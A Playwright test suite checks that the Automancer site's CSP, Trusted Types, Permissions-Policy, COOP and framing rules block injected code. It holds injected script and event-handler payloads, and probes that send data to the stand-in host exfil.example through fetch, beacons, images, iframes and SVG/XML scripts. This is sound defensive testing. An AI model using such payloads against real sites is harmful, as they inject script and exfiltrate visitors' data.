import { createHash } from 'node:crypto';
import { expect, test, type Page } from '@playwright/test';
import { SECURITY_CHECK_URL } from '../../src/config/site';
import { CHECK_FEATURES, DENIED_FEATURES, PAGE_FEATURES, TURNSTILE_ORIGIN } from '../../src/edge/permissions';
import { CHECK_FRAME, EDGE_PROBE, serveCheckFrame, stubTurnstile } from './check-frame';

test.beforeEach(({ page, baseURL }) => serveCheckFrame(page, baseURL));

// A policy string alone cannot prove that a browser refuses injected code.
// These harmless probes never send data or touch browser storage.
//
// Each probe arrives the way an attack would: as markup injected into the
// served HTML, or as extra code explicitly authorised by the policy. Trusted Types
// refuses the DOM's own ways of injecting a script, so the probes cannot add one.

/** Authorise only the test probe, keeping the other directives and script hashes intact. */
async function runPolicyProbe(page: Page, probe: string, unapproved = '') {
  await stubTurnstile(page);
  const hash = createHash('sha256').update(probe).digest('base64');
  await page.route('**/*', async (route) => {
    if (route.request().resourceType() !== 'document' || route.request().frame() !== page.mainFrame()) return route.fallback();
    const original = await route.fetch();
    const body = (await original.text()).replace(/<meta http-equiv="refresh"[^>]*>/i, '');
    const authorised = body.replace(/(<meta http-equiv="content-security-policy" content="[^"\n]*\bscript-src )/i, `$1'sha256-${hash}' `);
    const injection = (authorised === body ? '' : `<script>${probe}</script>`) + unapproved;
    const html = authorised.includes('</body>') ? authorised.replace('</body>', () => `${injection}</body>`) : authorised + injection;
    await route.fulfill({ response: original, body: html });
  });
}

/** Collect every CSP violation from the first byte, outside the page's policy. */
async function recordViolations(page: Page) {
  await page.addInitScript(() => {
    const seen: string[] = [];
    document.addEventListener('securitypolicyviolation', (event) => {
      seen.push(`${event.effectiveDirective} ${event.blockedURI}`);
    });
    Object.defineProperty(window, '__violations', { value: seen });
  });
  return () => page.evaluate(() => (window as unknown as { __violations: string[] }).__violations);
}

// Writes a string into each DOM sink that turns text into HTML or code and
// records, per sink, whether the browser allowed it or what it threw. Nothing
// written is attached to the document, so a sink that is allowed changes nothing.
const SINK_PROBE = `(() => {
  const results = {};
  const attempt = (name, write) => {
    try { write(); results[name] = 'allowed'; } catch (error) { results[name] = error.name; }
  };
  attempt('innerHTML', () => { document.createElement('div').innerHTML = '<a href="/">x</a>'; });
  attempt('outerHTML', () => { const p = document.createElement('p'); document.createElement('div').append(p); p.outerHTML = '<p>x</p>'; });
  attempt('insertAdjacentHTML', () => { document.createElement('div').insertAdjacentHTML('beforeend', '<form></form>'); });
  attempt('DOMParser', () => { new DOMParser().parseFromString('<p>x</p>', 'text/html'); });
  attempt('createContextualFragment', () => { document.createRange().createContextualFragment('<p>x</p>'); });
  attempt('iframe srcdoc', () => { document.createElement('iframe').srcdoc = '<p>x</p>'; });
  attempt('script src', () => { document.createElement('script').src = '/csp-probe.js'; });
  attempt('script text', () => { document.createElement('script').textContent = 'void 0'; });
  attempt('event handler attribute', () => { document.createElement('button').setAttribute('onclick', 'void 0'); });
  attempt('new policy', () => { trustedTypes.createPolicy('probe', { createHTML: (s) => s }); });
  try { Function('document.documentElement.dataset.probeEval = "ran"')(); } catch {}
  document.documentElement.dataset.sinkProbe = JSON.stringify(results);
})();`;

const REFUSED = {
  innerHTML: 'TypeError',
  outerHTML: 'TypeError',
  insertAdjacentHTML: 'TypeError',
  DOMParser: 'TypeError',
  createContextualFragment: 'TypeError',
  'iframe srcdoc': 'TypeError',
  'script src': 'TypeError',
  'script text': 'TypeError',
  'event handler attribute': 'TypeError',
  'new policy': 'TypeError',
};

test('pages refuse unapproved scripts, event handlers, eval and HTML strings', async ({ page }) => {
  await runPolicyProbe(page, SINK_PROBE, [
    '<script>document.documentElement.dataset.probeInline="ran"</script>',
    '<img alt="" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" onload="document.documentElement.dataset.probeHandler=\'ran\'">',
  ].join(''));
  const violations = await recordViolations(page);

  for (const path of ['/', '/contact/', '/field-notes/', '/services.html/index.html', '/no-such-page-security/']) {
    await page.goto(path);
    // A legacy redirect stub 301s to its page through the edge Worker, so only
    // assert the DOM-sink probe when the page-load module ran on the landed page.
    const hasMain = (await page.locator('script[src*="/_astro/BaseLayout.astro_astro_type_script_"]').count()) > 0;
    if (hasMain) await expect(page.locator('html')).toHaveAttribute('data-sink-probe', /./);
    // Violation events are queued by the browser, after script execution.
    await page.waitForTimeout(100);
    const result = await page.evaluate(() => ({
      inline: document.documentElement.dataset.probeInline === 'ran',
      handler: document.documentElement.dataset.probeHandler === 'ran',
      eval: document.documentElement.dataset.probeEval === 'ran',
      sinks: document.documentElement.dataset.sinkProbe
        ? (JSON.parse(document.documentElement.dataset.sinkProbe) as Record<string, string>)
        : null,
    }));
    expect(result, path).toEqual({ inline: false, handler: false, eval: false, sinks: hasMain ? REFUSED : null });
    // Eval of a string is a Trusted Types sink too, refused before script-src
    // (which has no 'unsafe-eval' either; tests/csp.test.ts) is consulted.
    const directives = new Set((await violations()).map((v) => v.split(' ')[0]));
    expect([...directives].sort(), path).toEqual(
      hasMain
        ? ['require-trusted-types-for', 'script-src-attr', 'script-src-elem', 'trusted-types']
        : ['img-src', 'script-src-attr', 'script-src-elem'],
    );
  }
});

// Cloudflare's script runs only in the security check frame on its own host (t27305): never in
// the page with the form, which no script may give a Trusted Types policy either. The frame
// cannot read the form or move the page, and the page takes a message only from that frame.
test("the contact page never runs Cloudflare's script, and its check frame cannot touch the form", async ({ page }) => {
  await runPolicyProbe(page, `(() => {
    try {
      trustedTypes.createPolicy('turnstile', {});
      document.documentElement.dataset.policyProbe = 'allowed';
    } catch (error) { document.documentElement.dataset.policyProbe = error.name; }
  })();`);
  const violations = await recordViolations(page);
  await page.goto('/contact/');
  await expect(page.locator('html')).toHaveAttribute('data-policy-probe', 'TypeError');
  await page.locator('#name').fill('FACTORY_TEST_NAME');
  const frame = page.locator('.turnstile-slot iframe');
  await expect(frame).toHaveAttribute('src', SECURITY_CHECK_URL);
  await expect(page.getByText('Security check', { exact: true })).toBeVisible();
  const check = page.frame({ url: CHECK_FRAME })!;
  await expect.poll(() => check.evaluate(() => typeof (window as unknown as { turnstile?: object }).turnstile)).toBe('object');
  expect(await page.evaluate(() => typeof (window as unknown as { turnstile?: object }).turnstile)).toBe('undefined');
  await expect(page.locator('script[src*="challenges.cloudflare.com"]')).toHaveCount(0);

  const reach = await check.evaluate(() => {
    const tried: Record<string, string> = {};
    try { tried.form = String((parent.document.getElementById('name') as HTMLInputElement).value); } catch (error) { tried.form = (error as Error).name; }
    try { top!.location.href = 'https://exfil.example/'; tried.navigate = 'allowed'; } catch (error) { tried.navigate = (error as Error).name; }
    return tried;
  });
  expect(reach).toEqual({ form: 'SecurityError', navigate: 'SecurityError' });
  expect(new URL(page.url()).hostname).not.toBe('exfil.example');
  await expect(page.locator('#name')).toHaveValue('FACTORY_TEST_NAME');

  // A token posted by anything but the check frame is ignored: Send waits for the frame's own
  // token, and without one it asks for the check and sends nothing.
  await page.locator('#email').fill('FACTORY_TEST_FORM@example.com');
  await page.locator('#time-sink').fill('FACTORY_TEST_MESSAGE');
  await page.route('https://api.automancer.uk/**', (route) => route.fulfill({ status: 500 }));
  await check.evaluate(() => parent.postMessage({ securityCheck: 'expired' }, '*'));
  const posted: string[] = [];
  page.on('request', (request) => { if (request.method() === 'POST' && request.url().startsWith('https://api.automancer.uk/')) posted.push(request.postData() ?? ''); });
  await page.getByRole('button', { name: 'Send it to Waseem' }).click();
  await page.evaluate(() => postMessage({ securityCheck: 'token', token: 'forged' }, '*'));
  await expect(page.locator('#form-error')).toHaveText('Please complete the security check above.', { timeout: 15_000 });
  expect(posted).toEqual([]);
  expect((await violations()).filter((v) => v.startsWith('require-trusted-types-for'))).toEqual([]);
});

// Even code the policy lets run (our own scripts, a dependency, Turnstile)
// cannot send a visitor's data elsewhere: every way out to another origin is
// refused by the browser before a request is made.
test('pages cannot send data to any other origin', async ({ page }) => {
  const leaked: string[] = [];
  await page.route('**/exfil.example/**', (route) => {
    leaked.push(route.request().url());
    return route.fulfill({ status: 204 });
  });
  await runPolicyProbe(page, `(() => {
    const out = 'https://exfil.example/collect?d=probe';
    fetch(out, { mode: 'no-cors' }).catch(() => {});
    try { navigator.sendBeacon(out, 'probe'); } catch {}
    const img = new Image(); img.src = out + '&via=img';
    const frame = document.createElement('iframe'); frame.src = out + '&via=frame'; document.body.append(frame);
    document.documentElement.dataset.exfilProbe = 'sent';
  })();`);
  const violations = await recordViolations(page);

  for (const path of ['/', '/contact/', '/field-notes/']) {
    await page.goto(path);
    await expect(page.locator('html')).toHaveAttribute('data-exfil-probe', 'sent');
    await page.waitForTimeout(300);
    const refused = (await violations()).filter((v) => v.includes('https://exfil.example')).map((v) => v.split(' ')[0]);
    expect([...new Set(refused)].sort(), path).toEqual(['connect-src', 'frame-src', 'img-src']);
  }
  expect(leaked).toEqual([]);
});

// Permissions-Policy (t36162): the browser itself reports what each document may use. A page
// holds only the clipboard (copy buttons) and what it passes to the security check frame; that
// frame passes the same features to Cloudflare's widget frame, which holds what it always held
// (src/edge/permissions.ts). A Chromium that knows a feature the policy does not name fails here,
// so a browser update cannot grant pages something new unnoticed.
test('pages, the check frame and the widget hold only the browser features they use', async ({ page }) => {
  type Policy = { featurePolicy: { features(): string[]; allowedFeatures(): string[] } };
  const features = (doc: { evaluate: Page['evaluate'] }) => doc.evaluate(() => {
    const policy = (document as unknown as Policy).featurePolicy;
    return { known: policy.features(), allowed: policy.allowedFeatures().sort() };
  });
  // Turnstile's widget frame, as api.js adds it: its own allow list and sandbox.
  const widget = `${TURNSTILE_ORIGIN}/journey-widget`;
  await stubTurnstile(page, `window.turnstile = { render() {
    const frame = document.createElement('iframe');
    frame.setAttribute('allow', 'cross-origin-isolated; fullscreen; autoplay; keyboard-map; gamepad; xr-spatial-tracking');
    frame.setAttribute('sandbox', 'allow-same-origin allow-scripts allow-popups');
    frame.src = '${widget}';
    document.getElementById('check').append(frame);
    return 'journey-widget';
  }, reset() {} }; window.onTurnstileLoad();`);
  await page.route(widget, (route) => route.fulfill({ contentType: 'text/html', body: '<!doctype html><title>widget</title>' }));
  const warnings: string[] = [];
  page.on('console', (message) => { if (/permissions.policy|unrecognized feature/i.test(message.text())) warnings.push(message.text()); });

  const named: string[] = [...DENIED_FEATURES, ...PAGE_FEATURES, ...CHECK_FEATURES];
  const checkFeatures = [...CHECK_FEATURES].sort();
  // The same header reaches macOS (Web Bluetooth) and Linux builds without
  // it. Only the latter may report this exact directive as unknown.
  let withoutBluetooth = false;
  for (const path of ['/', '/contact/']) {
    await page.goto(path);
    const { known, allowed } = await features(page);
    expect(known.filter((f) => !named.includes(f)), 'this Chromium knows features src/edge/permissions.ts does not name: deny each there').toEqual([]);
    withoutBluetooth = !known.includes('bluetooth') && await page.evaluate(() => !('bluetooth' in navigator));
    const expected = withoutBluetooth ? named.filter((f) => f !== 'bluetooth') : named;
    expect(expected.filter((f) => !known.includes(f)), 'src/edge/permissions.ts names features this Chromium no longer knows: remove them').toEqual([]);
    expect(allowed, path).toEqual([...PAGE_FEATURES, ...CHECK_FEATURES].sort());
  }
  await page.locator('#name').fill('FACTORY_TEST_NAME');
  await expect.poll(() => page.frame({ url: widget }) !== null, { timeout: 15_000 }).toBe(true);
  expect((await features(page.frame({ url: CHECK_FRAME })!)).allowed, 'check frame').toEqual(checkFeatures);
  expect((await features(page.frame({ url: widget })!)).allowed, 'widget frame').toEqual(checkFeatures);
  const unsupported = "Error with Permissions-Policy header: Unrecognized feature: 'bluetooth'.";
  expect(warnings.filter((warning) => !withoutBluetooth || warning !== unsupported)).toEqual([]);
});

// SVG and XML are active markup formats in browsers when opened directly and
// carry no <meta> tag; the edge Worker stamps default-src 'none' and Trusted
// Types on them (locally too: ops/edge/local.mjs serves dist/ through it).
test('active SVG and XML endpoints refuse injected scripts and outbound requests', async ({ page }) => {
  const leaked: string[] = [];
  await page.route('**/exfil.example/**', (route) => {
    leaked.push(route.request().url());
    return route.fulfill({ status: 204 });
  });
  await page.route('**/*', async (route) => {
    const url = new URL(route.request().url());
    if (url.pathname !== '/assets/images/logo.svg' && url.pathname !== '/field-notes/rss.xml') {
      return route.fallback();
    }
    const original = await route.fetch();
    const text = await original.text();
    const body = url.pathname.endsWith('.svg')
      ? text.replace('</svg>', '<script>document.documentElement.setAttribute("data-ran","1");fetch("https://exfil.example/svg",{mode:"no-cors"}).catch(()=>{})</script></svg>')
      : text.replace('</rss>', '<script xmlns="http://www.w3.org/1999/xhtml">document.documentElement.setAttribute("data-ran","1");fetch("https://exfil.example/xml",{mode:"no-cors"}).catch(()=>{})</script></rss>');
    return route.fulfill({ response: original, body });
  });

  for (const path of ['/assets/images/logo.svg', '/field-notes/rss.xml']) {
    await page.goto(path);
    await page.waitForTimeout(150);
    const ran = await page.evaluate(() => document.documentElement.getAttribute('data-ran'));
    expect(ran, path).toBeNull();
  }
  expect(leaked).toEqual([]);
});

// Every page sends Cross-Origin-Opener-Policy: same-origin (ops/edge/worker.js), so a
// site that opens one in a window gets a closed handle back: it cannot later send that
// window to a look-alike page, message it or count its frames. No response may carry
// NEL, Report-To or Reporting-Endpoints, which would have the browser post reports to
// a server for days after the visit, outside the page's CSP. The headers come from the
// edge Worker, which serves the local run as it serves production.
test('byte-range requests get complete HTML and partial downloads for unchanged files', async ({ request, isMobile }) => {
  test.skip(!isMobile, 'HTTP range handling is independent of viewport');
  const identity = { 'Accept-Encoding': 'identity' };
  const headers = { ...identity, Range: 'bytes=0-63' };

  for (const path of ['/privacy/', '/index%2ehtml']) {
    const full = await request.get(path, { headers: identity });
    expect(full.status(), path).toBe(200);
    const ranged = await request.get(path, { headers });
    expect(ranged.status(), path).toBe(200);
    expect(ranged.headers()['content-range'], path).toBeUndefined();
    expect(ranged.headers()['x-content-type-options'], path).toBe('nosniff');
    expect((await ranged.body()).equals(await full.body()), path).toBe(true);
  }

  const image = await request.get('/og/pages/home.png', { headers });
  expect(image.status()).toBe(206);
  expect(image.headers()['content-range']).toMatch(/^bytes 0-63\/\d+$/);
  const bytes = await image.body();
  expect(bytes.length).toBe(64);
  expect(bytes.subarray(0, 8).toString('hex')).toBe('89504e470d0a1a0a');
});

test('a site that opens a page in a window cannot take it over, and no page asks the browser to report anywhere', async ({ page, context, baseURL }) => {
  await context.route('https://opener.example/**', (route) =>
    route.fulfill({ contentType: 'text/html', body: '<!doctype html><title>another site</title>' }),
  );
  for (const path of ['/', '/contact/']) {
    const response = await page.request.get(new URL(path, baseURL).href);
    // Cloudflare adds account-level reporting after workers.dev returns.
    // Check the documented provider headers and the real zone independently.
    if (baseURL === EDGE_PROBE) {
      const headers = response.headers();
      expect(headers['reporting-endpoints']).toBeUndefined();
      if (headers.nel || headers['report-to']) {
        expect(JSON.parse(headers.nel)).toEqual({ report_to: 'cf-nel', success_fraction: 0, max_age: 604800 });
        expect(JSON.parse(headers['report-to'])).toEqual({
          group: 'cf-nel', max_age: 604800,
          endpoints: [{ url: expect.stringMatching(/^https:\/\/a\.nel\.cloudflare\.com\/report\/v4\?/) }],
        });
      }
    }
    const site = baseURL === EDGE_PROBE ? await page.request.get('https://automancer.uk' + path) : response;
    for (const name of ['nel', 'report-to', 'reporting-endpoints']) expect(site.headers()[name], `${path} ${name}`).toBeUndefined();

    await page.goto('https://opener.example/');
    const popupEvent = context.waitForEvent('page');
    await page.evaluate((url) => {
      (window as unknown as { victim: Window | null }).victim = window.open(url, 'victim');
    }, new URL(path, baseURL).href);
    const popup = await popupEvent;
    await popup.waitForLoadState('load');
    const handle = await page.evaluate(() => {
      const w = (window as unknown as { victim: Window }).victim;
      try {
        w.location.href = 'https://opener.example/look-alike';
      } catch {
        /* a severed handle may throw or do nothing */
      }
      return { closed: w.closed, frames: w.length };
    });
    expect(handle.closed, `${path}: the opener's handle is closed`).toBe(true);
    await popup.waitForTimeout(500);
    expect(popup.url(), `${path}: the opened page was not sent elsewhere`).toBe(new URL(path, baseURL).href);
    expect(await popup.evaluate(() => window.opener as Window | null), `${path}: the page cannot reach its opener`).toBeNull();
    await popup.close();
  }
});

// The edge Worker reads the site from its GitHub Pages address, so that address serves every
// page too, without the Worker's frame-ancestors, COOP or nosniff (t23224). Each page's first
// script sends a reader there to the same page on automancer.uk, and a stranger's frame of it
// ends on automancer.uk, which refuses to be framed. Against production the real Pages copy is
// read (deploy.yml publishes it seconds before the journey); otherwise the Pages address serves
// the build under test without the Worker's headers, as Pages does, and automancer.uk is a
// stand-in carrying the Worker's framing rule.
test('the GitHub Pages copy sends readers to automancer.uk and cannot be framed', async ({ page, context, baseURL }) => {
  const PAGES = 'https://automancer-ltd.github.io/automancer-site';
  const production = process.env.JOURNEY_URL === 'https://automancer.uk';
  if (!production) {
    await context.route('https://automancer-ltd.github.io/**', (route) => {
      servePagesCopy(route).catch(() => route.abort());
    });
    async function servePagesCopy(route: import('@playwright/test').Route) {
      const path = new URL(route.request().url()).pathname;
      if (!path.startsWith('/automancer-site/')) return route.fulfill({ status: 404 });
      const copy = await route.fetch({ url: new URL(path.slice('/automancer-site'.length), baseURL).href });
      return route.fulfill({ status: copy.status(), contentType: copy.headers()['content-type'], body: await copy.body() });
    }
    await context.route('https://automancer.uk/**', (route) => route.fulfill({
      contentType: 'text/html',
      headers: { 'content-security-policy': "frame-ancestors 'none'" },
      body: '<!doctype html><title>Services &amp; pricing | Automancer</title><h1>automancer.uk</h1>',
    }));
  }
  await context.route('https://framer.example/**', (route) => route.fulfill({
    contentType: 'text/html',
    body: `<!doctype html><title>another site</title><iframe src="${PAGES}/services/" width="800" height="600"></iframe>`,
  }));

  await page.goto(`${PAGES}/services/?service=workflow-sprint#offers`);
  await page.waitForURL('https://automancer.uk/**');
  expect(page.url()).toBe('https://automancer.uk/services/?service=workflow-sprint#offers');
  await expect(page).toHaveTitle(/^(Services|AI consultant for UK small businesses).*\| Automancer$/); // production serves the release before this one until its edge copy is replaced

  await page.goto('https://framer.example/');
  const frame = page.frames().find((f) => f !== page.mainFrame())!;
  await expect.poll(() => frame.url(), { message: 'the framed copy left github.io' }).not.toContain('github.io');
  // automancer.uk refuses the frame, so nothing of the site is drawn inside it.
  await expect.poll(() => frame.evaluate(() => document.title).catch(() => ''), { message: 'nothing of the site is drawn in the frame' }).not.toMatch(/Automancer/);
});
